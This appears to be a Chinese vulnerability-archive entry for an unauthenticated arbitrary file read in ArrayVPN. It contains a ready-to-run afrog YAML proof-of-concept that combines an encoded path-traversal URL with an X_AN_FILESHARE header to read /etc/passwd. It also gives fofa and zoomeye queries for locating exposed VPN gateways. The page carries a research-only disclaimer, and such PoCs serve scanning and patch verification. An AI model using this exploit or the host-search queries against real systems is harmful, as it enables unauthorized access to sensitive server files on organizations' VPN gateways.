---
title: 'array-vpn-addfolder-fileread: ArrayVPN 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ArrayVPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/array-vpn-addfolder-fileread.yaml
biupoc_url: https://poc.biu.life/ti/xvBV60ATizlyGXhVW0w1ykD5uFvtNQG3VPFOZ_5E80AlLJ2I0tnnnsGoLpey-D6PTvPGSWAoGf0bmMqvdkVFnLCVTAWnWu1VZnLkRFKcck987t7sXVM0
references:
- https://github.com/zeroChen00/exp-poc/blob/main/ArrayVPN%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/pocwiki/blob/main/Array_VPN%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cloud.baidu.com/article/3811634
- https://jiwo.org/ken/detail.php?id=3402
- https://cn-sec.com/archives/2235173.html
- https://s4e.io/tools/array-vpn-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/array-vpn-lfi.yaml
---

# array-vpn-addfolder-fileread: ArrayVPN 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xvBV60ATizlyGXhVW0w1ykD5uFvtNQG3VPFOZ_5E80AlLJ2I0tnnnsGoLpey-D6PTvPGSWAoGf0bmMqvdkVFnLCVTAWnWu1VZnLkRFKcck987t7sXVM0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ArrayVPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Array的 fshare_template 接口可构造特定的请求包进行未授权任意文件读取，从而造成服务器敏感信息泄露。fofa: app="Array-VPN"zoomeye: app:"Array Networks secure access gateways VPN server httpd"

## PoC

```yaml
id: array-vpn-addfolder-fileread

info:
  name: ArrayVPN 任意文件读取漏洞
  author: Y3y1ng
  severity: high
  verified: true
  description: |-
    Array的 fshare_template 接口可构造特定的请求包进行未授权任意文件读取，从而造成服务器敏感信息泄露。
    fofa: app="Array-VPN"
    zoomeye: app:"Array Networks secure access gateways VPN server httpd"
  reference:
    - https://mp.weixin.qq.com/s/pJQIAox1EK9gE-XHF62UuQ
  tags: array,vpn,fileread
  created: 2023/12/04

rules:
  r0:
    request:
      method: GET
      path: /prx/000/http/localhost/client_sec/%25%30%30%2e%2e%2f%2e%2e%2f%2e%2e%2f%61%64%64%66%6f%6c%64%65%72
      headers:
        X_AN_FILESHARE: uname=t; password=t; sp_uname=t; flags=c3248;fshare_template=../../../../../../../../etc/passwd
    expression: |
      "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_array-vpn-addfolder-fileread-arrayvpn-任意文件读取漏洞.yaml`](../../pocs/2025/2025_array-vpn-addfolder-fileread-arrayvpn-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/array-vpn-addfolder-fileread.yaml
- https://github.com/zeroChen00/exp-poc/blob/main/ArrayVPN%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/zan8in/pocwiki/blob/main/Array_VPN%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://cloud.baidu.com/article/3811634
- https://jiwo.org/ken/detail.php?id=3402
- https://cn-sec.com/archives/2235173.html
- https://s4e.io/tools/array-vpn-arbitrary-file-read
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/array-vpn-lfi.yaml
